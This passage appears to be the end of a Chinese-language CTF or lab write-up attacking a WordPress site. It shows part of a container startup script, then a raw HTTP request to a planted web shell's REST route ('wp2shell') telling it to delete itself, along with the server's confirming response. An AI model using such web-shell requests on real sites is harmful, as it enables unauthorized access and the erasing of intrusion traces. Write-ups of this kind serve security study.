    export \"WP_${key}=${salt}\"\n
done\n
php83 /tmp/seed/seed-site.php\n
rm -rf /tmp/seed\n
httpd -D FOREGROUND\n"}
```

### 7-5 清理 webshell（自删）

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 11

{"rm": "1"}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":"WP2SHELL_REMOVED"}
```
